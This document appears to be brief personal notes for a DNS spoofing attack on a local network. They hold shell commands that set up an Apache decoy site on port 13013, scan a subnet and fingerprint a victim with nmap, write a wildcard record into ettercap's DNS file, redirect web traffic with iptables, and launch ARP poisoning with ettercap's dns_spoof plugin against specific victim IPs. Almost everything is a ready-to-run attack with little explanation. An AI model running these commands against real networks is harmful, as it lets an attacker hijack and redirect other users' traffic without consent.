# DNS Spoofing
```bash
mkdir -p /var/www/ghost

touch /var/www/ghost/ghost.md

echo "# ghost" > /var/www/ghost/ghost.md

tee /etc/apache2/sites-available/ghost.conf > /dev/null <<'EOF'
<VirtualHost *:13013>
    DocumentRoot /var/www/ghost
    ErrorLog ${APACHE_LOG_DIR}/ghost_error.log
    CustomLog ${APACHE_LOG_DIR}/ghost_access.log combined

    <Directory /var/www/ghost>
        Options +Indexes
    </Directory>
</VirtualHost>
EOF

echo "Listen 13013" | tee -a /etc/apache2/ports.conf

a2ensite ghost.conf
apache2ctl configtest
systemctl start apache2
systemctl reload apache2
```
```bash
apt search ettercap

apt install ettercap-text-only -y

# search hosts
nmap -sn -T4 -n 192.168.0.0/24

nmap -sS -O -T4 192.168.0.197

nano /etc/ettercap/etter.dns
# add
* A 192.168.0.161

# port redirect
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 13013

# start the attack (victim: 192.168.0.197, gateway: 192.168.0.1)
ettercap -T -q -i eth0 -P dns_spoof -M arp /192.168.0.197///
ettercap -T -q -i eth0 -P dns_spoof -M arp /172.18.100.175///
```
